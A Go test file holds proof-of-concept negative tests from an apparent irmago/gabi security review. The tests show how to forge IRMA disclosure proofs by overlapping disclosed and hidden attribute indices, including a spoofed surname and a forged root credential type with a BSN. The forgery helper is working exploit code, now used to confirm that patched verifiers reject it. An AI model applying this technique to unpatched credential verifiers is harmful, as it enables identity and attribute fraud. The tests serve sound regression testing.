package irma

// Unit proof-of-concept tests for finding A of the irmago security review of 2026-12-11
// (irmago-security-review-2026-12-11.md, section 3.A): disclosure forgery through
// overlapping disclosed/hidden attribute indices.
//
// Nothing in gabi's ProofD verification requires the key sets of ADisclosed and
// AResponses to be disjoint. For an index k present in both, a prover holding a genuine
// credential can disclose any value a' of its choosing, while the response in AResponses
// proves knowledge of m_k − a' (m_k being the real value). The CL verification equation
// still holds, because the R_k factors cancel in the exponent:
//
//	R_k^{c·a'} · R_k^{r'_k} = R_k^{c·a'} · R_k^{r_k − c·a'} = R_k^{r_k}
//
// so the proof verifies, and the verifier reads the attacker-chosen a' from ADisclosed.
// This applies to the metadata attribute (index 1) as well, which decides the credential
// type, the expiry date and the key counter, so any credential type of the same issuer
// key can be claimed from any single credential of that issuer.
//
// Covered here are evidence steps 2–4 of the report:
//   - control: honest disclosure of familyname "Doe" verifies;
//   - attack:  the same credential convinces the verifier of familyname "Rutte";
//   - attack:  the same credential convinces the verifier of root.BSN = "999999990",
//     although no root credential was ever issued.
//
// Finding B is covered in zz_poc_issuance_forge_test.go. The structural index checks from
// the report's remediation plan have been implemented (in gabi: keys(ADisclosed) ∩
// keys(AResponses) = ∅, together covering exactly 0..n-1 for the key, within pk.R, with
// 0 hidden; in irmago: len(AttributeTypes)+2 attributes and 1 ∈ ADisclosed), so these are
// now negative tests: the forged proofs are expected to be rejected.

import (
	"testing"
	"time"

	"github.com/privacybydesign/gabi"
	"github.com/privacybydesign/gabi/big"
	"github.com/privacybydesign/gabi/gabikeys"
	"github.com/stretchr/testify/require"
)

// The irma server puts context 1 in every session request (irmaserver/helpers.go), and
// the requestor nonce is 0 unless the request specifies one.
var (
	zzPocContext = big.NewInt(1)
	zzPocNonce   = big.NewInt(0)
)

// zzPocIssuerKeys returns the private and public key of the specified demo issuer.
func zzPocIssuerKeys(t *testing.T, conf *Configuration, issid IssuerIdentifier) (*gabikeys.PrivateKey, *gabikeys.PublicKey) {
	sk, err := conf.PrivateKeys.Latest(issid)
	require.NoError(t, err)
	require.NotNil(t, sk)
	pk, err := conf.PublicKey(issid, sk.Counter)
	require.NoError(t, err)
	require.NotNil(t, pk)
	return sk, pk
}

// zzPocEncodeAttributeValue encodes an attribute value the way issuers do (see
// CredentialRequest.AttributeList): for metadata version 3+, value << 1 + 1.
func zzPocEncodeAttributeValue(value string) *big.Int {
	i := new(big.Int).SetBytes([]byte(value))
	i.Lsh(i, 1)
	return i.Add(i, big.NewInt(1))
}

// zzPocMetadataAttribute builds the metadata attribute (credential attribute index 1) as
// the issuer builds it for the specified credential type.
func zzPocMetadataAttribute(credTypeID string, counter uint, issuedAt time.Time) *big.Int {
	meta := NewMetadataAttribute(0x03)
	meta.setKeyCounter(counter)
	meta.setCredentialTypeIdentifier(credTypeID)
	meta.setSigningDate(issuedAt)
	meta.setDefaultValidityDuration()
	return meta.Int
}

// zzPocIssueCredential honestly issues the credential specified by credreq, playing both
// the issuer and the wallet, as the server and client do during an issuance session.
func zzPocIssueCredential(t *testing.T, conf *Configuration, credreq *CredentialRequest) *gabi.Credential {
	sk, pk := zzPocIssuerKeys(t, conf, credreq.CredentialTypeID.IssuerIdentifier())
	credreq.KeyCounter = sk.Counter
	attrs, err := credreq.AttributeList(conf, 0x03, nil, time.Now())
	require.NoError(t, err)

	secret, err := gabi.GenerateSecretAttribute()
	require.NoError(t, err)
	nonce2, err := gabi.GenerateNonce()
	require.NoError(t, err)

	builder, err := gabi.NewCredentialBuilder(pk, zzPocContext, secret, nonce2, nil, nil)
	require.NoError(t, err)
	msg, err := builder.CommitToSecretAndProve(zzPocNonce)
	require.NoError(t, err)

	issuer := gabi.NewIssuer(sk, pk, zzPocContext)
	signed, err := issuer.IssueSignature(msg.U, attrs.Ints, nil, nonce2, nil)
	require.NoError(t, err)

	cred, err := builder.ConstructCredential(signed, attrs.Ints)
	require.NoError(t, err)
	return cred
}

// zzPocVerifyDisclosure cryptographically verifies the proof and matches the disclosed
// attributes against the request, as the irma server does in handlePostDisclosure and
// handlePostCommitments (Disclosure.VerifyAgainstRequest).
func zzPocVerifyDisclosure(
	t *testing.T, conf *Configuration, proof *gabi.ProofD,
	indices DisclosedAttributeIndices, request *DisclosureRequest,
) ([][]*DisclosedAttribute, ProofStatus) {
	disclosure := &Disclosure{Proofs: gabi.ProofList{proof}, Indices: indices}
	attrs, status, err := disclosure.VerifyAgainstRequest(
		conf, request, request.GetContext(), request.GetNonce(nil), nil, nil, false,
	)
	require.NoError(t, err)
	return attrs, status
}

// zzPocForgeDisclosure builds the forged ProofD of finding A. The forgeries map attribute
// indices to the values the attacker wants to disclose; those indices end up in both
// ADisclosed (with the forged value) and AResponses (with the honest response adjusted by
// the challenge times the forged value). The base proof is rebuilt with fresh randomizers
// until all adjusted responses satisfy the response size check that gabi performs.
func zzPocForgeDisclosure(
	t *testing.T, cred *gabi.Credential, disclosed []int, forgeries map[int]*big.Int,
) *gabi.ProofD {
	maxResponse := new(big.Int).Lsh(big.NewInt(1), cred.Pk.Params.LmCommit+1)
	for attempt := 0; attempt < 64; attempt++ {
		proof, err := cred.CreateDisclosureProof(disclosed, nil, false, zzPocContext, zzPocNonce)
		require.NoError(t, err)
		withinBounds := true
		for k, forged := range forgeries {
			response := new(big.Int).Set(proof.AResponses[k]) // honest response r_k = rand_k + c·m_k
			response.Sub(response, new(big.Int).Mul(proof.C, forged))
			if response.Sign() < 0 || response.Cmp(maxResponse) >= 0 {
				withinBounds = false
				break
			}
			proof.AResponses[k] = response
			proof.ADisclosed[k] = new(big.Int).Set(forged)
		}
		if withinBounds {
			return proof
		}
	}
	require.FailNow(t, "forged responses did not fit within gabi's response size bounds")
	return nil
}

// Finding A, evidence steps 1-3 of the report: a credential issued with familyname "Doe"
// convinces the verifier of familyname "Rutte".
func TestZZPocADisclosureForgery(t *testing.T) {
	conf := parseConfiguration(t)
	fullName := NewCredentialTypeIdentifier("irma-demo.MijnOverheid.fullName")

	// Step 1: honest issuance of irma-demo.MijnOverheid.fullName{familyname="Doe"}.
	cred := zzPocIssueCredential(t, conf, &CredentialRequest{
		CredentialTypeID: fullName,
		Attributes:       map[string]string{"firstnames": "John", "firstname": "John", "familyname": "Doe"},
	})

	// Attribute indices: 0 = secret, 1 = metadata, 2 = firstnames, 3 = firstname,
	// 4 = familyname, 5 = prefix.
	familyname := NewAttributeTypeIdentifier("irma-demo.MijnOverheid.fullName.familyname")
	request := NewDisclosureRequest(familyname)
	request.Context = zzPocContext
	request.Nonce = zzPocNonce
	indices := DisclosedAttributeIndices{{{CredentialIndex: 0, AttributeIndex: 4}}}

	// Step 2 (control): an honest disclosure verifies and discloses "Doe".
	honest, err := cred.CreateDisclosureProof([]int{1, 4}, nil, false, zzPocContext, zzPocNonce)
	require.NoError(t, err)
	attrs, status := zzPocVerifyDisclosure(t, conf, honest, indices, request)
	require.Equal(t, ProofStatusValid, status)
	require.Equal(t, "Doe", *attrs[0][0].RawValue)

	// Step 3 (attack): index 4 is present in both ADisclosed and AResponses, disclosing
	// "Rutte" although the credential was issued with "Doe". The structural index checks
	// reject the overlap, so the forged proof no longer verifies.
	forged := zzPocForgeDisclosure(t, cred, []int{1}, map[int]*big.Int{
		4: zzPocEncodeAttributeValue("Rutte"),
	})
	attrs, status = zzPocVerifyDisclosure(t, conf, forged, indices, request)
	require.Empty(t, attrs)
	require.Equal(t, ProofStatusInvalid, status)
	t.Logf("[BLOCKED] verifier rejected the forged familyname disclosure")
}

// Finding A, evidence step 4 of the report: the same fullName credential convinces the
// verifier of an irma-demo.MijnOverheid.root BSN disclosure, although no root credential
// was ever issued: the metadata attribute (index 1) is forged to the root credential type
// in the same way as the BSN value at index 2.
func TestZZPocADisclosureForgeryCredentialType(t *testing.T) {
	conf := parseConfiguration(t)
	issuerid := NewIssuerIdentifier("irma-demo.MijnOverheid")
	fullName := NewCredentialTypeIdentifier("irma-demo.MijnOverheid.fullName")

	// Honest issuance of a fullName credential; no root credential is ever issued.
	cred := zzPocIssueCredential(t, conf, &CredentialRequest{
		CredentialTypeID: fullName,
		Attributes:       map[string]string{"firstnames": "John", "firstname": "John", "familyname": "Doe"},
	})
	sk, _ := zzPocIssuerKeys(t, conf, issuerid)

	// The attacker claims root.BSN = "999999990". Index 1 is forged to the root
	// credential type, so the verifier interprets index 2 as the BSN attribute.
	metaRoot := zzPocMetadataAttribute("irma-demo.MijnOverheid.root", sk.Counter, time.Now())
	forged := zzPocForgeDisclosure(t, cred, nil, map[int]*big.Int{
		1: metaRoot,
		2: zzPocEncodeAttributeValue("999999990"),
	})

	bsn := NewAttributeTypeIdentifier("irma-demo.MijnOverheid.root.BSN")
	request := NewDisclosureRequest(bsn)
	request.Context = zzPocContext
	request.Nonce = zzPocNonce
	indices := DisclosedAttributeIndices{{{CredentialIndex: 0, AttributeIndex: 2}}}

	attrs, status := zzPocVerifyDisclosure(t, conf, forged, indices, request)
	require.Empty(t, attrs)
	require.Equal(t, ProofStatusInvalid, status)
	t.Logf("[BLOCKED] verifier rejected the forged root credential type disclosure")
}
